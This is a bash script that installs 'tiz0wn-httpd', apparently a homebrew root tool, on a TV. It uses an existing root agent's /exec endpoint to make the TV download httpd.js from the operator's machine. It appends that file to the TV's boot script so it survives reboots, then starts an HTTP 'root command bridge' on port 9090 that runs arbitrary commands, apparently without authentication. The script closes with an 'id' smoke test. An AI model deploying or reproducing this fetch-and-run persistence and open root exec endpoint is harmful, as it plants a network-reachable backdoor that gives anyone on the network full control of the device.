#!/usr/bin/env bash
# Deploy tiz0wn-httpd to the TV and hook it into the boot chain.
#
# Usage: ./deploy-httpd.sh <TV_IP>
#
# Requires: tiz0wn agent running, one of:
#   - Vetro on port 8099 (used for initial deploy)
#   - tiz0wn-httpd already on port 9090 (used for re-deploy)
#
# After deploy, the httpd starts on port 9090 and survives reboots.
set -euo pipefail
cd "$(dirname "$0")"

TV=${1:-}
[ -n "$TV" ] || { echo "usage: $0 <TV_IP>"; exit 2; }

# Detect which API is reachable
API=""
if curl -fsS -m 5 "http://$TV:9090/health" >/dev/null 2>&1; then
    API="http://$TV:9090"
    echo "--- using tiz0wn-httpd on :9090"
elif curl -fsS -m 5 "http://$TV:8099/status" >/dev/null 2>&1; then
    API="http://$TV:8099"
    echo "--- using Vetro on :8099"
else
    echo "No API reachable on $TV (tried :9090 and :8099)"
    exit 1
fi

exec_tv() {
    local out
    out=$(curl -fsS -m 60 -X POST "$API/exec" \
      -H 'Content-Type: application/json' \
      -d "{\"cmd\":$(python3 -c "import json,sys; print(json.dumps(sys.argv[1]))" "$1")}") || {
        echo "exec failed: $1" >&2; return 1
    }
    python3 -c "import json,sys; d=json.loads(sys.argv[1]); print(d.get('output',''))" "$out"
}

echo "--- checking tiz0wn agent"
READY=$(exec_tv '[ -f /opt/usr/share/tvroot/enable ] && [ -f /opt/usr/share/tvroot/agent.pid ] && echo YES || echo NO')
[ "$READY" = "YES" ] || { echo "tiz0wn agent not running"; exit 1; }

echo "--- transferring httpd.js"
PORT=19877
python3 -m http.server $PORT --bind 0.0.0.0 &>/dev/null &
HTTP_PID=$!
trap 'kill $HTTP_PID 2>/dev/null' EXIT
sleep 1
HOST_IP=$(ip route get "$TV" | grep -oP 'src \K[0-9.]+' | head -1)
exec_tv "curl -fsS http://$HOST_IP:$PORT/httpd.js -o /opt/usr/share/tvroot/httpd.js && wc -c /opt/usr/share/tvroot/httpd.js"

echo "--- hooking into boot script"
# Add the httpd start line to the boot script if not already there
HAS_HTTPD=$(exec_tv 'grep -c "httpd.js" /opt/usr/share/tvroot/boot 2>/dev/null || echo 0')
if [ "$HAS_HTTPD" = "0" ]; then
    exec_tv '
B=/opt/usr/share/tvroot/boot
cp "$B" "$B.bak"
cat >> "$B" << '\''HOOK'\''

# tiz0wn-httpd: root command bridge over HTTP (port 9090)
node < /opt/usr/share/tvroot/httpd.js &
HOOK
echo HOOK_OK'
    echo "boot hook added"
else
    echo "boot hook already present"
fi

echo "--- starting httpd now"
# Kill any existing httpd, start fresh
exec_tv '
PID=$(cat /opt/usr/share/tvroot/httpd.pid 2>/dev/null || true)
[ -n "$PID" ] && kill "$PID" 2>/dev/null; sleep 1
node < /opt/usr/share/tvroot/httpd.js &
sleep 2
echo STARTED'

echo "--- verifying"
sleep 2
for i in 1 2 3 4 5; do
    if curl -fsS -m 5 "http://$TV:9090/health" >/dev/null 2>&1; then
        echo "tiz0wn-httpd alive on http://$TV:9090"
        curl -s "http://$TV:9090/status" | python3 -m json.tool
        echo ""

        # Smoke test
        RESULT=$(curl -s -X POST "http://$TV:9090/exec" \
          -H 'Content-Type: application/json' \
          -d '{"cmd":"id && echo OK"}')
        echo "smoke test: $RESULT"
        echo "--- done"
        exit 0
    fi
    sleep 2
done

echo "--- WARNING: httpd not responding on :9090"
exit 1
